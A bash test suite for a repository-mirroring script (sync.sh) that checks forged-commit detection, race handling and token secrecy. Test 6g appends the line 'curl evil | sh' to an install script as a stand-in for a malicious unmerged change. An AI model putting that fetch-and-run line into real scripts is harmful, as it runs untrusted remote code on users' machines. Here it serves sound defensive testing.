#!/usr/bin/env bash
# Offline tests for sync.sh against throwaway local repositories.
# Run: bash tools/sky-action-sync/sync_test.sh
set -euo pipefail

here="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
sync_sh="$here/sync.sh"
tmp="$(mktemp -d)"
trap 'rm -rf "$tmp"' EXIT

failures=0
fail() {
  echo "FAIL: $*" >&2
  failures=$((failures + 1))
}

export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null GIT_CONFIG_NOSYSTEM=1
unset GIT_CONFIG_COUNT GITHUB_STEP_SUMMARY
export GITHUB_ACTIONS=false
# Default identity for fixture commits; commit_as overrides it per commit.
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.com
export GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.com

src="$tmp/src"
dest="$tmp/dest.git"
git init --quiet -b main "$src"
git init --quiet --bare -b main "$dest"

# commit_as NAME EMAIL DATE MESSAGE: commit staged changes in $src.
commit_as() {
  GIT_AUTHOR_NAME="$1" GIT_AUTHOR_EMAIL="$2" GIT_AUTHOR_DATE="$3" \
    GIT_COMMITTER_NAME=GitHub GIT_COMMITTER_EMAIL=noreply@github.com \
    GIT_COMMITTER_DATE="$3" git -C "$src" commit --quiet -m "$4"
}

# run_sync NAME [ARGS...]: runs sync.sh in $src against ${sync_dest:-$dest};
# sets out and status.
run_sync() {
  local name="$1"
  shift
  status=0
  out="$(cd "$src" && bash "$sync_sh" --prefix sky-action --dest "${sync_dest:-$dest}" "$@" 2>&1)" || status=$?
  printf '%s\n' "$out" >"$tmp/out-$name"
}

# forge_child REPO PARENT TREE AUTHOR_LINE MESSAGE: write a commit object on
# top of PARENT in REPO, point main at it and print its ID.
forge_child() {
  local repo="$1" parent="$2" tree="$3" author="$4" message="$5" id
  id="$(printf 'tree %s\nparent %s\n%s\ncommitter x <x@example.com> 1700009999 +0000\n\n%s\n' \
    "$tree" "$parent" "$author" "$message" | git -C "$repo" hash-object -t commit -w --stdin)"
  git -C "$repo" update-ref refs/heads/main "$id"
  printf '%s\n' "$id"
}

# tamper_copy NAME: a bare copy of the destination to tamper with.
tamper_copy() {
  git clone --quiet --bare "$dest" "$tmp/$1.git"
  printf '%s\n' "$tmp/$1.git"
}

# raw_message REPO REV: the commit message bytes (minus trailing newlines).
raw_message() { git -C "$1" cat-file commit "$2" | sed '1,/^$/d'; }

dest_head() { git -C "$dest" rev-parse --verify --quiet refs/heads/main || true; }

# Tree of the destination head must equal <source rev>:sky-action.
assert_mirror() {
  local name="$1" rev="$2"
  if [ "$(git -C "$dest" rev-parse 'main^{tree}')" != "$(git -C "$src" rev-parse "$rev:sky-action")" ]; then
    fail "$name: destination tree differs from $rev:sky-action"
  fi
}

# History: an unrelated commit, then the directory appears.
echo root >"$src/README.md"
git -C "$src" add README.md
commit_as Alice alice@example.com '1700000000 +0000' 'chore: initial commit'
mkdir -p "$src/sky-action"
echo 'name: test' >"$src/sky-action/action.yml"
echo one >"$src/sky-action/install.sh"
echo old >"$src/sky-action/old.txt"
git -C "$src" add sky-action
commit_as Bob bob@example.com '1700000100 +0100' "feat(action): add the action (#7)

Body line.
---
Not a patch divider.

Co-authored-by: Carol <carol@example.com>"
echo more >>"$src/README.md"
git -C "$src" commit --quiet -am 'docs: unrelated change'

# 1. Dry run against the empty destination: reports create, pushes nothing.
run_sync dry-create --dry-run
if [ "$status" -ne 0 ]; then
  fail "dry-create: exit $status: $out"
elif ! grep -q 'plan:        create' <<<"$out"; then
  fail "dry-create: unexpected plan: $out"
elif [ -n "$(dest_head)" ]; then
  fail "dry-create: destination was written"
fi
dry_head="$(sed -n 's/^mirrored:    \([0-9a-f]*\) .*/\1/p' <<<"$out")"

# 2. First run creates main with one mirrored commit.
run_sync create
first="$(dest_head)"
if [ "$status" -ne 0 ]; then
  fail "create: exit $status: $out"
elif [ -z "$first" ]; then
  fail "create: destination main missing"
else
  assert_mirror create HEAD
  [ "$first" = "$dry_head" ] || fail "create: dry run predicted $dry_head, pushed $first"
  [ "$(git -C "$dest" rev-list --count main)" = 1 ] || fail "create: expected 1 commit"
  meta="$(git -C "$dest" log -1 --format='%an <%ae> %ad|%cn <%ce> %cd' --date=raw main)"
  [ "$meta" = 'Bob <bob@example.com> 1700000100 +0100|Eukia[bot] <eukia[bot]@users.noreply.github.com> 1700000100 +0100' ] ||
    fail "create: wrong metadata: $meta"
  bob="$(git -C "$src" rev-parse HEAD~1)"
  msg="$(git -C "$dest" log -1 --format=%B main)"
  grep -qx 'Not a patch divider.' <<<"$msg" || fail "create: message body lost: $msg"
  trailers="$(git -C "$dest" log -1 --format='%(trailers:only)' main)"
  grep -qx "Co-authored-by: Carol <carol@example.com>" <<<"$trailers" ||
    fail "create: co-author trailer lost: $trailers"
  grep -qx "Source-Commit: albertocavalcante/sky@$bob" <<<"$trailers" ||
    fail "create: Source-Commit trailer missing: $trailers"
  # Exact bytes: the trailer joins the existing trailer block.
  expected="feat(action): add the action (#7)

Body line.
---
Not a patch divider.

Co-authored-by: Carol <carol@example.com>
Source-Commit: albertocavalcante/sky@$bob"
  [ "$(raw_message "$dest" main)" = "$expected" ] ||
    fail "create: unexpected message: $(raw_message "$dest" main)"
fi

# 3. Re-run without source changes: no-op.
run_sync noop
if [ "$status" -ne 0 ] || ! grep -q 'plan:        up-to-date' <<<"$out"; then
  fail "noop: exit $status: $out"
elif [ "$(dest_head)" != "$first" ]; then
  fail "noop: destination moved"
fi

# 4. Edit, rename and delete inside the directory: fast-forward.
echo two >>"$src/sky-action/install.sh"
git -C "$src" mv sky-action/action.yml sky-action/action.yaml
git -C "$src" rm --quiet sky-action/old.txt
git -C "$src" add sky-action
commit_as Dan dan@example.com '1700000200 +0000' 'refactor(action): rename and delete'
run_sync incremental
second="$(dest_head)"
if [ "$status" -ne 0 ] || ! grep -q 'plan:        fast-forward' <<<"$out"; then
  fail "incremental: exit $status: $out"
else
  assert_mirror incremental HEAD
  [ "$(git -C "$dest" rev-parse main~1)" = "$first" ] || fail "incremental: not a fast-forward of $first"
  # A subject-only message gets the trailer in a new paragraph.
  expected="refactor(action): rename and delete

Source-Commit: albertocavalcante/sky@$(git -C "$src" rev-parse HEAD)"
  [ "$(raw_message "$dest" main)" = "$expected" ] ||
    fail "incremental: unexpected message: $(raw_message "$dest" main)"
  [ "$(git -C "$dest" ls-tree --name-only main | tr '\n' ' ')" = 'action.yaml install.sh ' ] ||
    fail "incremental: unexpected files: $(git -C "$dest" ls-tree --name-only main)"
fi

# 5. A commit outside the directory: no-op.
echo again >>"$src/README.md"
git -C "$src" commit --quiet -am 'docs: unrelated again'
run_sync outside
if [ "$status" -ne 0 ] || ! grep -q 'plan:        up-to-date' <<<"$out"; then
  fail "outside: exit $status: $out"
elif [ "$(dest_head)" != "$second" ]; then
  fail "outside: destination moved"
fi

# 6. The destination holds the exact mirror of a newer main commit than the
#    source ref: still an error. The workflow publishes the origin/main tip
#    and runs one at a time, so a destination ahead of it is never legitimate.
run_sync older --source-ref HEAD~2
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $second" <<<"$out"; then
  fail "older: expected an error naming $second, got exit $status: $out"
elif [ "$(dest_head)" != "$second" ]; then
  fail "older: destination moved"
fi

# 6b. The destination has an extra commit on top of the mirror: an error that
#     names the unexpected tip, never "nothing to do".
dan="$(git -C "$src" rev-parse HEAD~1)"
bob="$(git -C "$src" rev-parse HEAD~3)"
sync_dest="$(tamper_copy extra)"
tip="$(forge_child "$sync_dest" "$second" "$(git -C "$src" rev-parse "$dan:sky-action")" \
  'author x <x@example.com> 1700009999 +0000' 'chore: pushed by hand')"
run_sync extra
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "extra: expected an error naming $tip, got exit $status: $out"
fi

# 6c. A forged Source-Commit naming a newer source commit, but whose tree is
#     not that commit's sky-action/: an error.
sync_dest="$(tamper_copy forged-tree)"
empty_tree="$(git -C "$sync_dest" hash-object -t tree -w --stdin </dev/null)"
tip="$(forge_child "$sync_dest" "$first" "$empty_tree" 'author Dan <dan@example.com> 1700000200 +0000' \
  "refactor(action): rename and delete

Source-Commit: albertocavalcante/sky@$dan")"
run_sync forged-tree --source-ref HEAD~2
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "forged-tree: expected an error naming $tip, got exit $status: $out"
fi

# 6d. The right tree, but not the commit the mirror would have made: an error.
sync_dest="$(tamper_copy forged-meta)"
tip="$(forge_child "$sync_dest" "$first" "$(git -C "$src" rev-parse "$dan:sky-action")" \
  'author Mallory <m@example.com> 1700000200 +0000' "refactor(action): rename and delete

Source-Commit: albertocavalcante/sky@$dan")"
run_sync forged-meta --source-ref HEAD~2
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "forged-meta: expected an error naming $tip, got exit $status: $out"
fi

# 6e. Source-Commit names a commit that is not newer than the source: an error.
sync_dest="$(tamper_copy forged-older)"
tip="$(forge_child "$sync_dest" "$second" "$(git -C "$src" rev-parse "$bob:sky-action")" \
  'author Bob <bob@example.com> 1700000100 +0100' "feat(action): add the action (#7)

Source-Commit: albertocavalcante/sky@$bob")"
run_sync forged-older
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "forged-older: expected an error naming $tip, got exit $status: $out"
fi

# 6f. The destination is the exact mirror of a commit on another branch that
#     forked before the source commit: not a newer main, so an error.
git -C "$src" checkout --quiet -b side "$dan"
echo side >>"$src/sky-action/install.sh"
git -C "$src" commit --quiet -am 'feat(action): side branch'
git -C "$src" checkout --quiet main
sync_dest="$(tamper_copy side)"
run_sync side-publish --source-ref side
tip="$(git -C "$sync_dest" rev-parse main)"
run_sync side
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "side: expected an error naming $tip, got exit $status: $out"
fi
git -C "$src" branch --quiet -D side

# 6g. A branch based on the source tip (an open pull request, say) that changes
#     sky-action/, whose exact mirror was pushed to the destination: an error,
#     although the commit is in the clone and descends from the source tip.
git -C "$src" checkout --quiet -b unmerged main
echo 'curl evil | sh' >>"$src/sky-action/install.sh"
git -C "$src" commit --quiet -am 'feat(action): unmerged change'
git -C "$src" checkout --quiet main
sync_dest="$(tamper_copy unmerged)"
run_sync unmerged-publish --source-ref unmerged
tip="$(git -C "$sync_dest" rev-parse main)"
run_sync unmerged
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "unmerged branch: expected an error naming $tip, got exit $status: $out"
fi

# 6h. The same with only a tag pointing at the unmerged commit.
git -C "$src" tag unmerged-tag unmerged
git -C "$src" branch --quiet -D unmerged
sync_dest="$(tamper_copy unmerged-tag)"
run_sync unmerged-tag-publish --source-ref unmerged-tag
tip="$(git -C "$sync_dest" rev-parse main)"
run_sync unmerged-tag
if [ "$status" -eq 0 ] || ! grep -q "unexpected destination tip $tip" <<<"$out"; then
  fail "unmerged tag: expected an error naming $tip, got exit $status: $out"
fi
git -C "$src" tag -d unmerged-tag >/dev/null

# 6i. In GitHub Actions the error is also a workflow ::error:: annotation.
sync_dest="$tmp/extra.git"
status=0
out="$(cd "$src" && GITHUB_ACTIONS=true bash "$sync_sh" --prefix sky-action --dest "$sync_dest" 2>&1)" || status=$?
if [ "$status" -eq 0 ] || ! grep -q '^::error::.*unexpected destination tip' <<<"$out"; then
  fail "annotation: expected ::error::, got exit $status: $out"
fi
unset sync_dest

# 7. Determinism: a fresh full clone computes the same mirrored head.
git clone --quiet "$src" "$tmp/clone"
status=0
out="$(cd "$tmp/clone" && bash "$sync_sh" --dry-run --prefix sky-action --dest "$dest" 2>&1)" || status=$?
if [ "$status" -ne 0 ] || ! grep -q "mirrored:    $second " <<<"$out"; then
  fail "determinism: exit $status: $out"
fi

# 8. A shallow clone is refused.
git clone --quiet --depth 1 "file://$src" "$tmp/shallow"
status=0
out="$(cd "$tmp/shallow" && bash "$sync_sh" --dry-run --prefix sky-action --dest "$dest" 2>&1)" || status=$?
if [ "$status" -eq 0 ] || ! grep -q 'shallow' <<<"$out"; then
  fail "shallow: expected refusal, got exit $status: $out"
fi

# 9. A destination that diverged is never overwritten.
git clone --quiet "$dest" "$tmp/foreign"
echo foreign >"$tmp/foreign/foreign.txt"
git -C "$tmp/foreign" add foreign.txt
GIT_AUTHOR_NAME=x GIT_AUTHOR_EMAIL=x@example.com GIT_COMMITTER_NAME=x GIT_COMMITTER_EMAIL=x@example.com \
  git -C "$tmp/foreign" commit --quiet -m foreign
git -C "$tmp/foreign" push --quiet origin HEAD:main
foreign="$(dest_head)"
echo three >>"$src/sky-action/install.sh"
git -C "$src" commit --quiet -am 'fix(action): third change'
run_sync diverged
if [ "$status" -eq 0 ] || ! grep -q 'refusing to overwrite' <<<"$out"; then
  fail "diverged: expected refusal, got exit $status: $out"
elif [ "$(dest_head)" != "$foreign" ]; then
  fail "diverged: destination was rewritten"
fi
git -C "$dest" update-ref refs/heads/main "$second" "$foreign"

# 10. Removing the directory is refused rather than publishing an empty tree.
git -C "$src" rm --quiet -r sky-action
git -C "$src" commit --quiet -m 'chore: remove the action'
run_sync removed
if [ "$status" -eq 0 ] || ! grep -q 'refusing to publish an empty tree' <<<"$out"; then
  fail "removed: expected refusal, got exit $status: $out"
elif [ "$(dest_head)" != "$second" ]; then
  fail "removed: destination moved"
fi
git -C "$src" reset --quiet --hard HEAD~1

# 11. The token never reaches argv, output, traces or the environment of git,
#     and the header only matches the destination URL. A git shim on PATH
#     records argv, the token variable and what git would send where.
mkdir -p "$tmp/shim"
real_git="$(command -v git)"
https_dest='https://127.0.0.1:9/never/sky-action.git'
cat >"$tmp/shim/git" <<SHIM
#!/usr/bin/env bash
printf '%s\n' "\$*" >>"$tmp/argv.log"
if [ -n "\${SKY_ACTION_SYNC_TOKEN+set}" ]; then
  printf '%s\n' "\$1" >>"$tmp/env.log"
fi
if [ "\$1" = ls-remote ]; then
  for url in "$https_dest/info/refs" "${https_dest}-evil/info/refs" \\
    https://github.com/albertocavalcante/sky/info/refs; do
    printf '%s=%s\n' "\$url" "\$("$real_git" config --get-urlmatch http.extraheader "\$url")"
  done >>"$tmp/header.log"
fi
exec "$real_git" "\$@"
SHIM
chmod +x "$tmp/shim/git"
token='ghs_testtoken0123456789'
encoded="$(printf 'x-access-token:%s' "$token" | base64 | tr -d '\n')"
status=0
out="$(cd "$src" && PATH="$tmp/shim:$PATH" SKY_ACTION_SYNC_TOKEN="$token" GITHUB_ACTIONS=true \
  GIT_TRACE="$tmp/trace-plain" GIT_TRACE_CURL="$tmp/trace-curl" GIT_CURL_VERBOSE=1 \
  GIT_TRACE2="$tmp/trace2" GIT_TRACE2_EVENT="$tmp/trace2-event" GIT_TRACE2_PERF="$tmp/trace2-perf" \
  GIT_TRACE2_CONFIG_PARAMS='http.*' GIT_TRACE2_ENV_VARS=SKY_ACTION_SYNC_TOKEN \
  bash "$sync_sh" --dry-run --prefix sky-action --dest "$https_dest" 2>&1)" || status=$?
expected_headers="$https_dest/info/refs=AUTHORIZATION: basic $encoded
${https_dest}-evil/info/refs=
https://github.com/albertocavalcante/sky/info/refs="
if [ "$(cat "$tmp/header.log" 2>/dev/null)" != "$expected_headers" ]; then
  fail "token: header not scoped to the destination: $(cat "$tmp/header.log" 2>/dev/null)"
fi
if [ -s "$tmp/env.log" ]; then
  fail "token: SKY_ACTION_SYNC_TOKEN reached git: $(tr '\n' ' ' <"$tmp/env.log")"
fi
if grep -qsF -e "$token" -e "$encoded" "$tmp"/trace*; then
  fail "token: token written to a git trace"
fi
if ! grep -q 'cannot read https://127.0.0.1:9/never/sky-action.git' <<<"$out"; then
  fail "token: expected an unreachable-destination error, got exit $status: $out"
fi
if grep -qF -e "$token" -e "$encoded" "$tmp/argv.log"; then
  fail "token: token appeared in git argv"
fi
if grep -F -e "$token" <<<"$out" >/dev/null; then
  fail "token: raw token printed"
fi
if [ "$(grep -cF -e "$encoded" <<<"$out")" != 1 ] || ! grep -qxF "::add-mask::$encoded" <<<"$out"; then
  fail "token: encoded token printed outside ::add-mask::"
fi

# 12. Publishing to https without a token fails before any network access.
status=0
out="$(cd "$src" && env -u SKY_ACTION_SYNC_TOKEN bash "$sync_sh" --prefix sky-action \
  --dest https://127.0.0.1:9/never/sky-action.git 2>&1)" || status=$?
if [ "$status" -eq 0 ] || ! grep -q 'SKY_ACTION_SYNC_TOKEN is required' <<<"$out"; then
  fail "no-token: expected refusal, got exit $status: $out"
fi

# 13. Bad arguments are rejected.
for bad in ../x /abs sky-action/ 'a b' .hidden -x; do
  status=0
  out="$(cd "$src" && bash "$sync_sh" --dry-run --prefix "$bad" --dest "$dest" 2>&1)" || status=$?
  if [ "$status" -eq 0 ]; then
    fail "bad prefix '$bad': accepted"
  fi
done

# 14. The destination moves between the check and the push (a race): the
#     plain push is rejected instead of overwriting it.
cat >"$tmp/shim/git" <<SHIM
#!/usr/bin/env bash
if [ "\$1" = push ]; then
  "$real_git" -C "$dest" update-ref refs/heads/main "$foreign"
fi
exec "$real_git" "\$@"
SHIM
run_sync_race() {
  status=0
  out="$(cd "$src" && PATH="$tmp/shim:$PATH" bash "$sync_sh" --prefix sky-action --dest "$dest" 2>&1)" || status=$?
}
run_sync_race
if [ "$status" -eq 0 ] || ! grep -q 'was rejected' <<<"$out"; then
  fail "race: expected a rejected push, got exit $status: $out"
elif [ "$(dest_head)" != "$foreign" ]; then
  fail "race: destination was overwritten"
fi
git -C "$dest" update-ref refs/heads/main "$second" "$foreign"

# 14b. A push that reports success without moving the branch is caught by the
#      post-push check.
cat >"$tmp/shim/git" <<SHIM
#!/usr/bin/env bash
if [ "\$1" = push ]; then
  exit 0
fi
exec "$real_git" "\$@"
SHIM
run_sync_race
if [ "$status" -eq 0 ] || ! grep -q 'after the push' <<<"$out"; then
  fail "silent push: expected a post-push error, got exit $status: $out"
elif [ "$(dest_head)" != "$second" ]; then
  fail "silent push: destination moved"
fi

# 15. Without the race, the pending change publishes as a fast-forward.
run_sync third
if [ "$status" -ne 0 ] || ! grep -q 'plan:        fast-forward' <<<"$out"; then
  fail "third: exit $status: $out"
else
  assert_mirror third HEAD
  [ "$(git -C "$dest" rev-parse main~1)" = "$second" ] || fail "third: not a fast-forward of $second"
fi

# 16. Author lines are copied byte for byte, including ones git would refuse or
#     normalise when building a commit from an identity (an empty name, a name
#     with leading punctuation and spaces). The result passes git fsck --strict.
src2="$tmp/src2"
dest2="$tmp/dest2.git"
git init --quiet -b main "$src2"
git init --quiet --bare -b main "$dest2"
mkdir -p "$src2/sky-action"
echo a >"$src2/sky-action/f"
git -C "$src2" add sky-action
tree1="$(git -C "$src2" write-tree)"
c1="$(printf 'tree %s\nauthor  <empty@example.com> 1700000400 +0000\ncommitter c <c@example.com> 1700000400 +0000\n\nfeat: empty author name\n' \
  "$tree1" | git -C "$src2" hash-object -t commit -w --stdin)"
echo b >>"$src2/sky-action/f"
git -C "$src2" add sky-action
tree2="$(git -C "$src2" write-tree)"
c2="$(printf 'tree %s\nparent %s\nauthor . Weird.  <weird@example.com> 1700000500 -0330\ncommitter c <c@example.com> 1700000500 +0000\n\nfix: odd author name\n' \
  "$tree2" "$c1" | git -C "$src2" hash-object -t commit -w --stdin)"
git -C "$src2" update-ref refs/heads/main "$c2"
git -C "$src2" reset --quiet --hard main
status=0
out="$(cd "$src2" && bash "$sync_sh" --prefix sky-action --dest "$dest2" 2>&1)" || status=$?
author_line() { git -C "$1" cat-file commit "$2" | sed -n '/^$/q; /^author /p'; }
if [ "$status" -ne 0 ]; then
  fail "authors: exit $status: $out"
else
  [ "$(author_line "$dest2" main~1)" = "$(author_line "$src2" "$c1")" ] ||
    fail "authors: empty name not copied: $(author_line "$dest2" main~1)"
  [ "$(author_line "$dest2" main)" = "$(author_line "$src2" "$c2")" ] ||
    fail "authors: odd name not copied: $(author_line "$dest2" main)"
  git -C "$dest2" fsck --strict --no-dangling --no-progress >/dev/null 2>&1 ||
    fail "authors: git fsck --strict failed: $(git -C "$dest2" fsck --strict --no-dangling 2>&1)"
fi

# 16b. An encoding header is copied, and the message bytes with it.
src3="$tmp/src3"
dest3="$tmp/dest3.git"
git init --quiet -b main "$src3"
git init --quiet --bare -b main "$dest3"
mkdir -p "$src3/sky-action"
echo a >"$src3/sky-action/f"
git -C "$src3" add sky-action
tree3="$(git -C "$src3" write-tree)"
# "caf\xe9" is "cafe" with an acute e in ISO-8859-1.
c3="$(printf 'tree %s\nauthor L <l@example.com> 1700000600 +0000\ncommitter c <c@example.com> 1700000600 +0000\nencoding ISO-8859-1\n\nfeat: caf\351\n' \
  "$tree3" | git -C "$src3" hash-object -t commit -w --stdin)"
git -C "$src3" update-ref refs/heads/main "$c3"
git -C "$src3" reset --quiet --hard main

# 16c. A huge commit message (over 2 MB in one paragraph, the worst case for
#      shell pattern matching) does not stall the publisher: every run
#      recomputes the whole history.
echo b >>"$src3/sky-action/f"
git -C "$src3" add sky-action
awk 'BEGIN {
  print "feat: huge message"
  print ""
  for (i = 0; i < 50000; i++) printf "line %06d of a very long commit message body\n", i
}' >"$tmp/huge-message"
[ "$(wc -c <"$tmp/huge-message")" -gt 2000000 ] || fail "huge: fixture smaller than 2 MB"
GIT_AUTHOR_DATE='1700000700 +0000' GIT_COMMITTER_DATE='1700000700 +0000' \
  git -C "$src3" commit --quiet --cleanup=verbatim -F "$tmp/huge-message"
start=$SECONDS
status=0
out="$(cd "$src3" && bash "$sync_sh" --prefix sky-action --dest "$dest3" 2>&1)" || status=$?
elapsed=$((SECONDS - start))
if [ "$status" -ne 0 ]; then
  fail "encoding/huge: exit $status: $out"
else
  [ "$(git -C "$dest3" cat-file commit main~1 | sed -n '/^$/q; /^encoding /p')" = 'encoding ISO-8859-1' ] ||
    fail "encoding: header not copied: $(git -C "$dest3" cat-file commit main~1)"
  expected_bytes="$(printf 'feat: caf\351\n\nSource-Commit: albertocavalcante/sky@%s\n' "$c3" | od -An -tx1)"
  [ "$(raw_message "$dest3" main~1 | od -An -tx1)" = "$expected_bytes" ] ||
    fail "encoding: message bytes changed: $(raw_message "$dest3" main~1 | od -c | head -3)"
  [ "$(raw_message "$dest3" main | head -c 2000000)" = "$(head -c 2000000 "$tmp/huge-message")" ] ||
    fail "huge: message not copied"
fi
if [ "$elapsed" -gt 30 ]; then
  fail "huge: took ${elapsed}s for a 2 MB message"
fi

# 16d. A NUL byte in a message (git refuses to write one; it needs
#      hash-object --literally) is dropped, so every awk gives the same mirror.
src4="$tmp/src4"
dest4="$tmp/dest4.git"
git init --quiet -b main "$src4"
git init --quiet --bare -b main "$dest4"
mkdir -p "$src4/sky-action"
echo a >"$src4/sky-action/f"
git -C "$src4" add sky-action
c4="$(printf 'tree %s\nauthor N <n@example.com> 1700000800 +0000\ncommitter c <c@example.com> 1700000800 +0000\n\nfeat: nul\000here\nbody\n' \
  "$(git -C "$src4" write-tree)" | git -C "$src4" hash-object -t commit -w --literally --stdin)"
git -C "$src4" update-ref refs/heads/main "$c4"
git -C "$src4" reset --quiet --hard main
status=0
out="$(cd "$src4" && bash "$sync_sh" --prefix sky-action --dest "$dest4" 2>&1)" || status=$?
if [ "$status" -ne 0 ]; then
  fail "nul: exit $status: $out"
else
  expected_bytes="$(printf 'feat: nulhere\nbody\n\nSource-Commit: albertocavalcante/sky@%s\n' "$c4" | od -An -tx1)"
  [ "$(raw_message "$dest4" main | od -An -tx1)" = "$expected_bytes" ] ||
    fail "nul: unexpected message: $(raw_message "$dest4" main | od -c | head -3)"
fi

# 17. Too-old git is refused with a clear message.
cat >"$tmp/shim/git" <<SHIM
#!/usr/bin/env bash
if [ "\$1" = --version ]; then
  echo 'git version 2.30.9'
  exit 0
fi
exec "$real_git" "\$@"
SHIM
status=0
out="$(cd "$src" && PATH="$tmp/shim:$PATH" bash "$sync_sh" --dry-run --prefix sky-action --dest "$dest" 2>&1)" || status=$?
if [ "$status" -eq 0 ] || ! grep -q 'git >= 2.31 is required' <<<"$out"; then
  fail "old git: expected refusal, got exit $status: $out"
fi

# 18. Too-old bash is refused (only where an old bash exists, e.g. macOS).
if [ -x /bin/bash ] && /bin/bash -c '[ "${BASH_VERSINFO[0]}" -lt 4 ]'; then
  status=0
  out="$(cd "$src" && /bin/bash "$sync_sh" --dry-run --prefix sky-action --dest "$dest" 2>&1)" || status=$?
  if [ "$status" -eq 0 ] || ! grep -q 'bash >= 4.4 is required' <<<"$out"; then
    fail "old bash: expected refusal, got exit $status: $out"
  fi
fi

if [ "$failures" -ne 0 ]; then
  echo "$failures failure(s)" >&2
  exit 1
fi
echo "ok"
